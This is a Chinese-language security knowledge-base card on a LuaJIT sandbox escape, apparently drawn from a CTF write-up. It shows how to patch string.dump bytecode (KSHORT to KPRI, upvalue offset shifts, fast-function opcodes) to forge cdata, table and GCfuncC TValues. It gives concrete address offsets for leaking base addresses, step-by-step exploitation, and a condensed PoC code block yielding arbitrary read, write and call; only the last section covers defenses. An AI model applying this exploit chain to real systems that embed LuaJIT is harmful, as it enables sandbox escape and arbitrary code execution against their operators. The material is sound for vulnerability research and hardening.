---
id: binary-pwn-sandbox-escape-luajit-bytecode-kpri-tvalue-type-confusion-arb-rw-call
title: LuaJIT 字节码篡改沙箱逃逸：把 string.dump 字节码的 KSHORT 改 KPRI 伪造 TValue 类型，经伪 cdata/table/GCfuncC 得任意读写与调用
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: luajit-bytecode-patch-kpri-tvalue-fake-cdata-table-gcfunc
tags:
- pwn
- sandbox-escape
- luajit
- bytecode
- type-confusion
- tvalue
- arbitrary-read
- arbitrary-write
- arbitrary-call
- ffi
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1387
  verified_at: '2026-12-19T13:33:57+08:00'
  notes: 已通读原文（create.tpl.lua/script.lua/gen_shellcode.py/orig_exp.tpl.lua 与 01/02 图）核对：string.dump 字节码 KSHORT→KPRI（-32749/-32764/-32758/-32757/-32760 哨兵）、uv[0]+=2、sizebc==1 换 fast-function opcode、low32("")+132/2748、text_base-0x29090、strlen GOT+0x74058、ld_so-0x59e80 等均与原文一致；原文未声明 LuaJIT 版本，未设 affected_versions；dedup 仅自匹配，无同链重复。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-luajit-bytecode-kpri-tvalue-type-confusion-arb-rw-call/
draft: false
kb_aliases:
- LuaJIT 沙箱逃逸
- LuaJIT bytecode sandbox escape
- KPRI 类型混淆
- KSHORT 改 KPRI
- 伪造 cdata 指针任意读
- KPRI table 任意写
- 伪造 GCfuncC 任意调用
- luajit string.dump 篡改
- LuaJIT 字节码层伪造 TValue
---

## 一句话结论

当沙箱（或服务）允许 `loadstring`/`load` 加载攻击者提供的 Lua 字节码时，攻击者可离线用同版本 LuaJIT 编译函数并 `string.dump` 导出字节码，再用 ffi 改写字节码：把带哨兵值的 KSHORT 常量指令改成 KPRI、把单指令函数换成 string.byte/char/sub 的 fast-function opcode、把第 0 个 upvalue 偏移 +2 指向 frame-info TValue；利用 64 位 LuaJIT 的 TValue（高 32 位类型标签 + 低 32 位负载）做类型混淆，把 32 位地址重新解释成 `cdata<const char*>`/table/GCfuncC 指针，从而得到 32 位地址范围内的任意读、任意写与任意调用。

## 原理

- **字节码是可信边界外**：LuaJIT 的 `load`/`loadstring` 接受预编译字节码且不校验来源与完整性；原型里的常量、指令、upvalue 索引全部由攻击者控制，等价于给 LuaJIT VM 喂一份可任意构造的程序。
- **TValue 是 8 字节（高 32 位类型标签 + 低 32 位负载）**：在 64 位 LuaJIT 上，指针/数字的负载只有 32 位，高 32 位是类型标签。KPRI 指令把指令里的 32 位值按“primitive”类型打包成 TValue。攻击者把原本写数值的 KSHORT 指令（`local x = -327xx` 这类哨兵）改成 KPRI，就可以保留原 TValue 的低 32 位（地址），只换掉高 32 位的类型标签（GCstr\*/cdata/func/table），实现类型混淆。
- **字节码改造（原文 create 脚本的做法）**：
  1. `string.dump(evil, true)` 得字节码，按 ULEB128 遍历各原型（prototype 以 len 开头）。
  2. 对 `inner` 原型（numparams==0 且 sizeuv==3）：`uv[0] = uv[0] + 2`，让第 0 个 upvalue 指向栈上的 frame-info TValue（内容为 func|FRAME_VARG|delta）；把 rd <= -32749 的 KSHORT 改成 KPRI（`bc[0]=43, bc[3]=0`），其中 `-32749` 项同时把后两条指令字节清零——供后面把这段字节码当 cdata 对象。
  3. 对 sizebc==1 的 `s_byte`/`s_char`/`s_sub` 三个函数：把唯一的 return 指令换成 `147 + numparams` 的 fast-function opcode（LuaJIT 内 string.byte/string.char/string.sub 的快路径指令）；调用这些快路径会弄乱解释器状态，用含 cdata 字面量 `0LL` 的 `resync()` 函数（加载它顺带初始化 ffi 库但不注册全局）恢复。
- **取地址**：`iaddr = (inner * 2^1022 * 2^52) % 2^32`——frame-info TValue 里的 delta 很小，乘 2^1022 后成为 denormal 浮点，`% 2^32` 取出其中 func 低 32 位，即 `inner` 的 GCfuncL 地址。再 `istr = (iaddr - 4) + 2^52; istr = -32764`（KPRI str）把该对象当 GCstr，`s_sub(istr, 5, 8)` 读其 pc 字段（GCfuncL::pc）。
- **任意读**：`memory = (pc + 8) + 2^52; memory = -32758`（KPRI cdata）随后 `memory = memory + 0`，得到指向 `if false` 内被清零字节码处的 `cdata<const char*>: NULL`；之后 `memory[i] % 256` 按字节读 32 位地址空间的任意内存（原文写作 m_uint32/m_uint64）。
- **任意写**：构造伪造 table（`mctab_s` 字符串的前 16 字节充当 table 头，array 指针指向目标 jit_State/global_State 字段，原文用 `low32("") + 2748` 定位到 jit_State 的 patchins 附近字段）：`mctab = low32(mctab_s) + 16 + 2^52; mctab = -32757`（KPRI table）；`mctab[i] = v / 2^52 / 2^1022`（把 64 位值变成 denormal double 塞进 TValue）即写任意 qword。
- **任意调用**：`fshellcode = ub4(low32("") + 132) .. "\0\0\0\0" .. ub4(target) .. "\0\0\0\0"` 伪造 GCfuncC（其 lua_CFunction = target；`low32("") + 132` 取 global_State::bc_cfunc_int 附近固定偏移），`-32760` 转 KPRI(func) 后 `fshellcode()` 调用。
- **泄露基准**：空字符串 `""` 是 intern 在 global_State 内的 GCstr，`low32("")` 给出稳定基准：`text_base = m_uint64(low32("") - 4 + 0x80) - 0x29090`；`strlen_got = text_base + 0x74058`，读 GOT 得 `strlen` 地址 → `ld_so_base = strlen_addr - 0x59e80`（原文目标中 ld.so.1 与 libc 是同一文件）。

## 触发条件

- 目标进程嵌入 LuaJIT，且沙箱/接口能把攻击者提供的字节码交给 `loadstring`/`load`（或攻击者能写字节码到会被加载的位置）；只允许源码 eval 时此链不成立。
- 64 位 LuaJIT（TValue 负载为 32 位，因此任意读写限于低 4GB 地址空间内）。
- 攻击者能在本地用同版本 LuaJIT + ffi/bit 生成并修补字节码（离线准备；沙箱内只需 fromhex + loadstring）。
- 目标内存在可用的固定基准（如无 ASLR 的 State/global_State 区），或先用本原语泄露基址。

## 利用步骤

1. 本地写好 evil 函数（`inner(...)` 内含 `if false` 的 cdata 哨兵、`s_byte/s_char/s_sub`、`resync`、m_uint32、low32、ub4 等），`string.dump` 后按上文规则 patch，把结果 hex encode。
2. 沙箱执行 `loadstring(string.fromhex(hex))()` 触发。
3. 读：`low32("")` → text_base → 读 GOT 的 strlen → ld.so.1/libc 基址；之后 `memory[addr]` 任意读。
4. 写：用 KPRI(table) 的 `mctab[i] = v` 写目标地址（例如伪造 jit_State 的 mcode 字段，见关联卡；或伪造 lua_State/FILE 结构）。
5. 调用：伪造 GCfuncC（lua_CFunction=目标地址）后调用，进入 mprotect 包装或 shellcode。

## PoC

原文 PoC 由离线生成脚本（create 模板 + gen_shellcode.py 填 shellcode）和远程 `loadstring(fromhex(...))` 的 script 组成。最小核心（字节码 patch 与运行时原语）：

```lua
local estr = string.dump(evil, true)
local buf = ffi.new("uint8_t[?]", #estr+1, estr)
-- 遍历原型：inner(numparams==0,sizeuv==3): uv[0]=uv[0]+2;
--   KSHORT 且 rd<=-32749: bc[0]=43(KPRI); bc[3]=0; rd==-32749 时 bc[4]=0; bc[8]=0
-- sizebc==1: bc[0]=147+numparams; bc[2]=bit.band(1+numparams, 6)
-- 运行时原语（inner 内，经 KPRI 哨兵 -32764/-32758/-32757/-32760 构造）：
local iaddr = (inner * 2^1022 * 2^52) % 2^32
local memory = (pc + 8) + 2^52; memory = -32758; memory = memory + 0  -- cdata<const char*> 任意读
local mctab = low32(mctab_s) + 16 + 2^52; mctab = -32757             -- 伪 table 任意写
mctab[i] = v / 2^52 / 2^1022
local fshellcode = ...; fshellcode = -32760; fshellcode()             -- 伪 GCfuncC 任意调用
```

原文在 Zircon/Fuchsia 用户态沙箱题中验证：原 exp 的“任意地址读写（实际 4 字节范围）”和“任意地址调用”可分开单独使用。

## 变体与关联

- 关联 [[binary-pwn-sandbox-escape-luajit-jit-state-mcode-mprotect-rx]]：本原语的任意写被用于伪造 jit_State mcode 字段触发 mprotect 可执行页。
- 关联 [[binary-pwn-sandbox-escape-libc-double-fnptr-call-pivot-forged-file-state]]：本原语的任意调用被用于双函数指针调用跳板。
- 与 [[binary-pwn-sandbox-escape-lua51-bytecode-forloop-tvalue-fake-closure]] 的区别：那是 Lua 5.1 字节码（OP_FORLOOP 类型混淆 + 伪造 LClosure/Proto），本卡是 LuaJIT 的 TValue/KPRI 与 fast-function opcode。
- 与 [[ctf-pwn-luajit-jit-spray-array-index-immediate-mcode-offset]] 的区别：JIT Spray 是 mcode 错位执行立即数；本卡是字节码层直接伪造对象。

## 检测与防御

- 沙箱不要加载不可信字节码：禁止 `load`/`loadstring`/`string.dump` 或只允许源码字符串重新编译；禁用 ffi 库；对字节码做结构校验。
- 进程级隔离：子进程 + seccomp 限制 mprotect/mmap/execve；开启 ASLR，别让 State/global_State 落在固定地址。
- 检测：Lua 层出现 `string.dump`+字节篡改、异常 fast-function 调用、cdata 越界读等行为。
